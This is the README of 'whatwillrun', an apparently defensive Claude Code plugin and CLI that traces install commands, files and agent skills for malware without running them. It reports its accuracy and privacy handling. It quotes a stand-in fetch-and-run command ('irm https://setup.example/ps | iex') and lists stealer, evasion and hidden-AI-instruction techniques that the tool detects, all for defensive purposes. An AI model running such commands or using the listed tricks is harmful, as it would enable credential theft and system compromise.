> [!WARNING]
> **Under construction: do not use it for real yet.** I am still building whatwillrun: it changes every few days and makes mistakes. Look at it, try it, [tell me what is wrong](https://github.com/a12-shift/whatwillrun/issues), but do not let its answer decide what you open, install or run.

<div align="center">

# whatwillrun

**See what will really run before you install something.**

[![PyPI](https://img.shields.io/pypi/v/whatwillrun?color=orange)](https://pypi.org/project/whatwillrun/) [![CI](https://img.shields.io/github/actions/workflow/status/a12-shift/whatwillrun/ci.yml?branch=main&label=CI)](https://github.com/a12-shift/whatwillrun/actions/workflows/ci.yml) [![CodeQL](https://img.shields.io/github/actions/workflow/status/a12-shift/whatwillrun/codeql.yml?branch=main&label=CodeQL)](https://github.com/a12-shift/whatwillrun/actions/workflows/codeql.yml) [![Provenance](https://img.shields.io/badge/provenance-attested-brightgreen)](#check-it-before-you-install-it) [![Python](https://img.shields.io/badge/python-%3E%3D3.11-brightgreen)](https://pypi.org/project/whatwillrun/) [![License: MIT](https://img.shields.io/badge/license-MIT-yellowgreen)](LICENSE)

[Get started](#get-started) · [What you can give it](#what-you-can-give-it) · [Check it first](#check-it-before-you-install-it) · [Without Claude](#without-claude) · [Accuracy](#accuracy) · [Limits](#limits) · [Privacy](#privacy) · [Français](README.fr.md)

<picture>
  <source media="(max-width: 600px)" srcset="docs/check-phone.svg">
  <img src="docs/check.svg" width="100%" alt="Somebody gives Claude my-game.zip and asks if it is safe. A panel fills up beside the conversation: ZIP archive, 2 files, no threat for Microsoft Defender, never seen by VirusTotal. Then the file is read: it looks for the passwords saved in Chrome and Firefox, and sends them to a Discord channel. The answer is STOP: do not open it, and warn your friend, whose account may be stolen.">
</picture>

<sub>A real check, sped up, of a harmless copy of a common trap. Some steps are left out.</sub>

</div>

You are about to open a file from Discord, install an extension or paste a command that a website gave you. Ask Claude "is this safe?" first. whatwillrun takes the thing apart **without running it**, shows you each step, and answers **STOP**, **CHECK FIRST** or **NOTHING FOUND**. The report says whether it is malware, of which kind, what it would do on your PC, and what could not be checked. It never says "safe".

It is a plugin for [Claude Code](https://code.claude.com/docs/en/overview), free and open source. For install commands, there is also [a command line tool](#without-claude) that needs no AI.

## Get started

1. In Claude Code, type:

   ```text
   /plugin install whatwillrun --marketplace a12-shift/whatwillrun
   ```

   In the desktop app: **+**, **Plugins**, **Add marketplace**, then `a12-shift/whatwillrun`.

2. Type `/whatwillrun:setup`. It shows what your computer already has, asks before it installs anything, and ends with a try on a harmless trap.

3. Give Claude a file, a link, a command or a project, and ask "is this safe?".

| What it needs | Why | Without it |
|---|---|---|
| [uv](https://docs.astral.sh/uv/getting-started/installation/) | Runs the plugin, with Python | Nothing works |
| Analysis tools, 117 MB on Windows | Open archives and read programs. Official releases, compared with their fingerprints | It sees less, and says so |
| VirusTotal, optional | What 70 antivirus engines say. A free identity for you alone, without an account | The free sources still answer |

## With Claude Code

### What you can give it

| You give | What is looked at |
|---|---|
| A file | Its real type, what is hidden inside, its signature, what its code can do, what it starts when it is opened (macros, shortcuts, PDF actions) |
| A link or a mail | Imitated names, lists of dangerous sites, age and owner of the site, what the page asks for, and whether the promised file is really there. The page is read, never opened in a browser |
| A command | Every script that it fetches, down to the last program |
| A project, a package, an extension, an MCP server | What runs at installation, hidden orders for an AI, names that copy another one, the rights it asks for, whether the store has removed it |
| A skill, a plugin | All of that, and what it makes your AI do: every page and every script is read like code that runs, down to the ones hidden in a document or a picture |
| A tool that is risky even without a virus: an activator, a driver, an app that shares your connection, a cheat | Whether it steals, and separately [what it costs you anyway](#risky-without-being-malware) |

### The route

1. **Identify**: what it really is, whatever its name says.
2. **Open**: archives, installers and documents are taken apart.
3. **Already known?** Fingerprints and names are compared with public sources.
4. **Read inside**: rules and tools read the content, then Claude reads the places that they point at. When a program shows something serious, or is too long to be read whole, the route reads its instructions around the places that matter.
5. **Where it comes from**: who publishes it, since when, and whether this is the real one.
6. **Judge**: is it malware, and what will happen if you run it? One proof, or two serious signs of different kinds, give STOP. A young site or an unknown publisher never does: it is the context, and gives CHECK FIRST. A content that could not be read forbids NOTHING FOUND, and so does a silent source that could have changed the answer. VirusTotal and MalwareBazaar, which are optional, are just named as missing. The registers of known malware repeat each other: one answer is enough.

Claude may make the answer stricter. To set aside a sign, it must write the reason, which you see in the report. It can never set aside a proof or what antivirus engines say.

### Where you see it

| You use Claude Code in | You see |
|---|---|
| VS Code (extension 2.1.299 or later) | The panel beside the conversation |
| The desktop app, Code tab (2.1.286 or later) | The same panel, except in WSL and SSH sessions |
| A terminal (2.1.287 or later), also inside VS Code or JetBrains | The same panel if the window has 144 columns. In a smaller one, a line says where the check is, and `/route` opens the panel |
| `claude -p`, the Agent SDK, some cloud sessions | No panel. The answer, and the report as a page |

The panel shows what matters first: in red what is wrong, in amber what is worth a look, each with its source, and in green the number of steps that looked for something bad and met nothing. Green never means safe. A button shows every step.

Everywhere, the whole route is kept as a page, `report.html`, with the evidence and the list of what left your computer. The panel stays after `/clear`, and `/route` brings it back.

### Risky without being malware

Some tools steal nothing and still cost you something: an activator, an app that lends your connection to strangers, a program that gets around the limits of a service with your accounts, a driver loader, a game cheat. Stealers often hide in them, so they are checked like anything else, without a lecture. You get two answers that are never mixed:

- **Is it malware?** Yes, no sign, or not settled, with the proofs. A part that nobody could read keeps the answer at CHECK FIRST.
- **What does it do anyway?** A protection of Windows switched off, a driver with every right, serial numbers changed, an account that the service can close.

Such a tool is never NOTHING FOUND, even when it steals nothing. The plugin does not help to install it, and [nothing that it learns](#it-learns) can soften this answer. When only words point to it, the answer says "to be confirmed", because a filter or a translation can hold the same words.

### It learns

- **On your computer.** What was judged STOP is STOP again, and "it was fine last time" never counts. When Claude finds something that no step had seen, it can write a rule for the next checks. The rule must recognise the trap, and is refused if it also rings on ordinary files of your computer.
- **From you.** Say that an answer was wrong and why. The next check of the same thing takes it into account.
- **For everybody, if you want.** This is what happens:
  1. When it is worth it, and once for each lesson, the panel shows a button: a ticket is already written, in your language. It says what was checked, what the tool answered, what it should have answered and what shows it. It never holds your name, your folders or your private addresses. For a program it gives the name and the fingerprint, so that I can find it again; for a document or a personal link, neither.
  2. You press it, or say yes to Claude. The ticket opens on GitHub, and you press **Create**. There is nothing to write. It is public, and nothing leaves without you. Claude can hide the name and the fingerprint if you ask.
  3. I rebuild the trap as a harmless copy and check that the current version gets it wrong. Then I correct it, and run every attack again: none may get a softer answer.
  4. The next version brings the correction to everybody. If you ticked the box of the ticket, its notes thank you by your GitHub name. To get it without thinking about it: `/plugin`, **Marketplaces**, whatwillrun, **Enable auto-update**.

- **With a whole report.** When a check is over, you can share it. The panel first shows everything that others would read, without the name of your Windows account, your folders or anything about your PC. Claude can hide the name of the file too. You send the report (`shared.html`) to a friend, never the file that was checked, or you paste its text in a Gist of your own GitHub account. It is yours: you publish it, and you can remove it. No site collects these reports. Documents, mails and personal links stay with you.

A lesson can make an answer stricter, never softer. Otherwise the author of a trap would only have to teach the tool that the trap is fine.

### When a program resists

1. **Here, without running it.** VMProtect compresses the code of a program and puts it back when it starts. The tool undoes that compression by itself, then reads what comes out. It says how many functions stay in the private language of VMProtect.
2. **Elsewhere, without sending anything.** Its fingerprint is enough to see whether somebody already ran it in a sandbox.
3. **Elsewhere, if you want to.** You can send the file yourself to a service that runs it on a computer made for that. The page says the price first: what you send becomes public. The tool never sends a file.

If nothing bad shows up, the doubt stays: malware can notice that it is watched.

### Tools and sources

Existing tools, in fixed versions. Each download is compared with a fingerprint written in [tools.json](skills/whatwillrun/references/tools.json).

| Tool | What it does here |
|---|---|
| [Detect It Easy](https://github.com/horsicq/Detect-It-Easy) | Recognises the real type of a file and what protects its code (Windows and macOS) |
| [7-Zip](https://www.7-zip.org/) | Opens archives, installers and disk images |
| [YARA Forge](https://yarahq.github.io/) with [YARA-X](https://github.com/VirusTotal/yara-x) | 11,873 public rules that recognise known malware |
| [capa](https://github.com/mandiant/capa) and [FLOSS](https://github.com/mandiant/flare-floss) | List what a program is able to do and the text that it hides |
| [innounp](https://github.com/jrathlev/InnoUnpacker-Windows-GUI) | Opens the installers made with Inno Setup, with the plan of what they do (Windows) |
| [UPX](https://upx.github.io/) | Undoes its own compression, which hides the code of many programs (Windows and Linux) |
| [capstone](https://www.capstone-engine.org/) | Reads the instructions of a program around the places that matter |
| [ILSpy](https://github.com/icsharpcode/ILSpy) | Turns a .NET program back into code that can be read (Windows) |
| [GuardDog](https://github.com/DataDog/guarddog) | Its rules for traps in packages |
| [oletools](https://github.com/decalage2/oletools), [pefile](https://github.com/erocarrera/pefile), [LnkParse3](https://github.com/Matmaus/LnkParse3) | Office documents, Windows programs, shortcuts |
| Microsoft Defender | Scans the file on Windows, when it is there |

The sources need no account and no key: Team Cymru, Filescan.io, OSV.dev, winget, LOLDrivers, the stores of npm, PyPI, VS Code, Open VSX and Chrome, urlscan.io, the filtering DNS of Cloudflare, Control D and AdGuard, six public lists of dangerous sites, and the registers that tell the age of a site.

VirusTotal is optional. With your agreement, it gives you a free identity made for agents, with 1000 questions a day for you alone. With a key from an account of yours, it also tells what a program did in the sandboxes where others ran it.

## Check it before you install it

You should not trust a security tool because it says so. Here is how to check this one:

- **Give it to itself**, or to Claude without it: "read a12-shift/whatwillrun and tell me what it can do to my computer".
- **Read what it is allowed to do.** `claude plugin validate` on a copy of this repository lists what the panel does before anything is installed. The panel is one file, [register.tsx](hooks/register.tsx).
- **Check where the files come from.** The releases are built by GitHub Actions from the public code, never on my computer, and signed: [how to check one](SECURITY.md#check-a-release). [PyPI](https://pypi.org/project/whatwillrun/#files) shows the same proof.
- **Nothing changes in your back.** The libraries, the analysis tools and the GitHub Actions are pinned to an exact version, with a fingerprint.
- **Read what another scanner says.** The one of Cisco reads the skills after each change, and [its findings are explained one by one](SECURITY.md#what-another-scanner-says).
- **Look at the automatic checks**: more than 1,500 tests on Windows, macOS and Linux, [CodeQL](https://github.com/a12-shift/whatwillrun/actions/workflows/codeql.yml), and a job that refuses a version whose answers about [risky tools](#risky-without-being-malware) became softer.

What it starts, what it writes and what I count as a flaw are in [SECURITY.md](SECURITY.md).

## Without Claude

The `whatwillrun` command follows an install command to its end. No AI, no account, no key, and it works on Windows, macOS and Linux with Python 3.11 or later.

```sh
uv tool install whatwillrun
```

`pipx install whatwillrun` works too, and `uvx whatwillrun` tries it once without installing it.

<picture>
  <source media="(max-width: 600px)" srcset="docs/demo-phone.svg">
  <img src="docs/demo.svg" width="100%" alt="The camera falls into the command irm https://setup.example/ps | iex. Inside the address there is an encrypted PowerShell script, which hides a second one, which starts update.ps1 as administrator in a hidden window. That script is encrypted too: it tells the antivirus to ignore a folder and unpacks 1.exe there, a program unknown to VirusTotal. A STOP sign covers the screen, then the seven steps and four reasons are listed.">
</picture>

<sub>A harmless copy of a real campaign, spread by fake GitHub projects. The site does not exist and the programs are a few zeros.</sub>

`irm … | iex` and `curl … | sh` run a script that you have not read, which often fetches another one, which fetches a program. whatwillrun reads PowerShell, sh, bash and batch files the way the real interpreter would, on an imaginary computer. It opens what is hidden in base64, gzip, XOR or AES, and puts back together the commands cut in pieces.

### Usage

Put the command between quotes:

```console
$ whatwillrun "curl -fsSL https://bun.sh/install | bash"
Reading the addresses found here. Their owners can see that somebody is looking (--offline to avoid it).
NOTHING FOUND. I followed every step and nothing stood out.

What will run
   1. your command
   2.   install (shell script)  7.6 KB
        https://bun.sh/install
   3.     bun (program)         80 MB, in bun-linux-x64.zip
          https://github.com/oven-sh/bun/releases/latest/download/bun-linux-x64.zip
      2 more step(s) in code that this command would not reach

Where it comes from
  - bun.sh
  - oven-sh/bun: 97 554 stars, created in 2021, owner with 3 869 followers

Not checked
  - bun: I neither opened nor ran it. I only compared its fingerprint.
  - VirusTotal was not asked: set VT_API_KEY (free) to compare fingerprints.

What to do
  This is not a guarantee: check that the address is the one of the project that you want.
```

With a command that you do not trust, type `whatwillrun` alone and paste the command when it asks. Nothing in it can reach your terminal that way. If you forget the quotes, your terminal runs what comes after the `|`.

A STOP looks like [the whole answer to the command in the animation](docs/answer.md).

It also takes an address, a GitHub project or a file:

```sh
whatwillrun https://example.com/install.sh
whatwillrun astral-sh/uv
whatwillrun ./setup.ps1
```

### The three answers

| Answer | Exit code | Meaning |
|---|:-:|---|
| STOP | 2 | It does something that an ordinary installer has no reason to do. |
| CHECK FIRST | 1 | One thing is odd, or a step could not be followed. The answer says which. |
| NOTHING FOUND | 0 | Every step was followed or recognised, and nothing stood out. This is not a guarantee. |

Exit code 3 means that the check itself failed.

### Options

| Option | What it does |
|---|---|
| `--deep` | Looks for the reason of an alarm (see below) |
| `--infected` | Tells you what to do if you already ran the command |
| `--json` | Prints the full report as JSON |
| `--offline` | Reads the text only and contacts nobody |
| `--lang en`, `--lang fr` | Chooses the language of the answer (by default, French on a French system, English on any other) |
| `--shell powershell`, `shell` or `batch` | Corrects the language of the command when the guess is wrong |

### Is it a false alarm?

Antivirus engines often report honest tools. `--deep` checks whether the big engines agree, whether the name they give is the name of the project itself, and whether the file was published by the account that published the older versions.

```sh
whatwillrun --deep SpecterOps/SharpHound
```

This needs a [key for VirusTotal](#optional-keys): without its answer, a STOP stays a STOP.

If all of this explains the alarm, STOP becomes CHECK FIRST, with the explanation. It never becomes NOTHING FOUND. What is written in a script, such as an antivirus turned off or passwords stolen, is never excused, whoever wrote it. Neither a valid signature nor a sandbox that says "harmless" counts in its favour, because I measured that malware has them too.

### Optional keys

All three are free, and are read from the environment.

| Variable | What it adds |
|---|---|
| `VT_API_KEY` | What the antivirus engines of [VirusTotal](https://docs.virustotal.com/docs/please-give-me-an-api-key) say about a program |
| `ABUSECH_AUTH_KEY` | The malware collection of [MalwareBazaar](https://auth.abuse.ch/), for a non-commercial use only |
| `GITHUB_TOKEN` | More than 60 questions an hour to GitHub |

## What it catches

| | For example |
|---|---|
| Hidden code | encrypted with its key next to it, kept in a picture, sent by a DNS server, loaded in memory only |
| Antivirus evasion | antivirus turned off, a program run from a folder that it was told to ignore, an archive whose password is in the script |
| Lures | fake captchas that ask for "Windows + R" (ClickFix), site names with look-alike letters, a page that shows something else to browsers |
| Theft | passwords, keys or wallets read and sent away, keyboard recorded, fake password window |
| Control | remote control session, SSH key added for later, program that starts with the computer |
| Damage | disk, backups or system folders erased |
| Bad reputation | known malware, GitHub account without any history, signature taken back by its issuer |

The strongest signals give STOP on their own. The others need two of different kinds, because some honest installers do one of these things. The full list is in [docs/signals.md](docs/signals.md).

## How it works

1. It removes what hides the text, such as invisible characters and letters of another alphabet.
2. It reads the script and works out the variables, the conditions, the functions and what `sed`, `grep` or `awk` would print.
3. It fetches what the script would have fetched, opens it if it is encoded or compressed, and starts again with it.
4. It compares the fingerprint of each program with VirusTotal, MalwareBazaar or the free register of Team Cymru. If nobody knows the program, it looks in the catalogue of winget for the same file, or for the place where its publisher puts its programs.
5. It weighs the signals and the missing parts. A step that it could not follow forbids NOTHING FOUND.

The `whatwillrun` command has no code that can start a program or write a file, and a test checks it. The plugin starts the analysis tools of [the list](#tools-and-sources), as well as git, gh and the antivirus of the system, and never what it checks.

## Accuracy

The answers below are first tries, on commands and files that the tool had never met, with versions 0.1 and 0.2. For the programs and the malware, it received only a fingerprint. For the install commands, every program was declared clean, to measure how well the scripts are read:

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Install commands of known projects | 62 | 1 | 19 | 42 |
| Official programs, with keys | 115 | 2 | 39 | 74 |
| Official Windows installers, without a key | 100 | 0 | 42 | 58 |
| Harmless copies of known attacks | 55 | 11 | 34 | 10 |
| Published malware, with keys | 135 | 71 | 63 | 1 |
| Malware of the last two days, without a key | 100 | 7 | 93 | 0 |

Its mistakes were a STOP on winutil and on two official programs that more than 30 engines report, three installers declared NOTHING FOUND although it had missed a step, and eleven traps that it did not see. I corrected them, the two official programs in 0.5.0 only. The two rows with keys followed the old rule, where a number of engines was a proof: on the same answers, 0.5.2 gives STOP to 17 of the 135 malware, the ones that somebody analysed and gave to MalwareBazaar, and to none of the 115 official programs.

**Version 0.4.0, on the same lists**, measured again on 23 December 2026 without any key:

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Install commands of known projects | 103 | 0 | 15 | 88 |
| Official Windows installers | 100 | 0 | 34 | 66 |
| Harmless copies of known attacks | 55 | 44 | 11 | 0 |
| Malware of two days | 100 | 7 | 93 | 0 |

These corrected results are flattering, since I had seen the lists. Expect the first table from a script that the tool has never met. With a free key for VirusTotal and nothing but the fingerprint, none of the 100 malware gets STOP, and none gets NOTHING FOUND. It was 44 with 0.5.0: since 0.5.2, what antivirus engines say asks for a look and never proves alone. Something must be read in the file.

So expect CHECK FIRST often, even on good projects. The usual reason is a version so new that almost nobody had sent it to VirusTotal. The tool cannot excuse them, because 6 of the 100 malware were not reported by any engine either.

These numbers are about the command. **The plugin reads the files themselves.** Version 0.5.0, on files that it had never met, without any key and before Claude reads anything:

| | Number | STOP | CHECK FIRST | NOTHING FOUND |
|---|--:|--:|--:|--:|
| Malware received in the last hours | 60 | 8 | 52 | 0 |
| Honest installers of the week | 49 | 0 | 40 | 9 |

On skills, version 0.5.2 gives 26 STOP and 4 CHECK FIRST to 30 harmless copies of known tricks, and no STOP and 8 CHECK FIRST to 276 honest skills that I kept apart while I corrected the rules.

No malware of this table passed for clean and no honest file was accused, but the rules alone hesitate most of the time. What Claude finds by reading is not in this table.

The method, the raw results and every mistake are in [docs/measures.md](docs/measures.md). To measure the attacks again, clone the project and run `uv run python bench/run.py attacks`. It contacts nobody and takes a second.

## Limits

- Without Claude Code, it does not open programs. If the only thing wrong is inside a new `.exe`, you get "unknown to VirusTotal", which is a reason to wait, and no more.
- Without Claude Code, it names npm, pip, winget and Docker packages without opening them.
- In Python, JavaScript and VBScript, it only searches for known signs.
- It trusts the site of a publisher that winget has known for a year. If that site was hacked this morning, the new file looks normal. The answer says so.
- It does not recognise every copy of a known project. `--deep` warns you when a project takes the name of a much better known one, but a copy can choose another name.
- A file behind a login or a licence key is out of reach. The plugin says so, and asks you for the file.
- Nothing is run, even in a sandbox. A program locked with VMProtect, up to version 3.10, is opened without running it, and the report counts the functions that stay unreadable. Other locks (Themida, Enigma, a newer VMProtect) stay closed: the program gets CHECK FIRST, and Claude offers [to go further](#when-a-program-resists).
- A site can send one page to the tool and another one to you. The tool asks twice, as the command and as a browser, and tells you when the answers differ, but a careful attacker can still choose by country or by hour.

## Privacy

There are no statistics, and the `whatwillrun` command writes nothing on your disk. VirusTotal, MalwareBazaar and Team Cymru receive fingerprints, never files. The sites of the command are really contacted, so the owner of a trap can see that somebody looked at it. `--offline` contacts nobody.

The plugin keeps its reports, its tools and what it learned in `~/.whatwillrun`, and the identity of VirusTotal in `~/.config/vtai` if you accepted it. It deletes its copies of the files once the check is over. It sends fingerprints, the names of sites, packages and projects, and to VirusTotal the address of a link, never a file. Links with a personal part, such as a parcel or a password reset, are not visited unless you agree, and only the name of their site is told. When GitHub stops answering anonymous questions, it asks through `gh`, if you have it and are signed in. A report is only public if you publish it yourself. Each report lists what was told to whom. What Claude reads goes to Anthropic, like the rest of the conversation.

<details>
<summary>Who is contacted, with what, and when</summary>

| Who | What they receive | When |
|---|---|---|
| The sites written in the command and its scripts | An ordinary request, with your IP address and the name of the program that would ask for it (PowerShell, curl, a browser) | Always, except with `--offline` |
| GitHub | The names of the projects met on the way. With `--deep`, a search for projects of the same name | Same |
| VirusTotal | Fingerprints, never files | Only if you set `VT_API_KEY` |
| [MalwareBazaar](https://bazaar.abuse.ch/), a collection of malware | Fingerprints of programs, never files | Only if you set `ABUSECH_AUTH_KEY`, when VirusTotal has not already recognised a malware |
| [Team Cymru](https://hash.cymru.com/), through the DNS of Cloudflare | Fingerprints of programs, never files | When VirusTotal has no key, no answer left for today or has never seen the file |
| [winget](https://github.com/microsoft/winget-pkgs), the catalogue of Microsoft | A download of its index (4 MB), then the pages of up to four packages with a similar name. GitHub is asked how old a package is | When no engine reports a program and nobody vouches for it |

</details>

## Related projects

Other tools protect you from the same commands:

- [tirith](https://github.com/sheeki03/tirith) sits in your terminal and blocks a dangerous command when you type or paste it.
- [vet](https://github.com/vet-run/vet) shows what changed in a script since the last time, runs a linter on it, then asks before running it.
- [soothsay](https://github.com/rijuld/soothsay) says in plain English what a shell script would do, follows the scripts that it downloads, up to three levels, and can stop an agent.
- [safe](https://github.com/forloopcodes/safe) gives an installer a risk score from its code, known vulnerabilities and the reputation of its site.

I wrote whatwillrun because I wanted PowerShell as well as shell, encrypted scripts opened, the chain followed down to the programs, and the mistakes published with the results. Unlike vet, soothsay and safe, it never runs the command for you, even after a check.

These look at something else:

- [GuardDog](https://github.com/DataDog/guarddog) looks inside PyPI and npm packages.
- [SkillSpector](https://github.com/NVIDIA/SkillSpector), [agent-scan](https://github.com/snyk/agent-scan), [skill-scanner](https://github.com/cisco-ai-defense/skill-scanner) and [repo-forensics](https://github.com/alexgreensh/repo-forensics) read agent skills and MCP servers.
- [lurecheck](https://github.com/sadougu/lurecheck) recognises fake GitHub projects.
- [aeppo](https://github.com/emanuellzoe/aeppo) examines a project before you open it, and what is already installed.

## Contributing

A wrong answer is the most useful thing you can send me. With the plugin, tell Claude that the answer was wrong: the ticket is written for you. Otherwise, [open an issue](https://github.com/a12-shift/whatwillrun/issues/new/choose) with the command. [CONTRIBUTING.md](CONTRIBUTING.md) explains how to set up the project and how the code is organised. If you found a way to fool the tool, read [SECURITY.md](SECURITY.md) first.

## License

[MIT](LICENSE). The pictures use the font JetBrains Mono, under the [Open Font License](docs/font-license.txt).
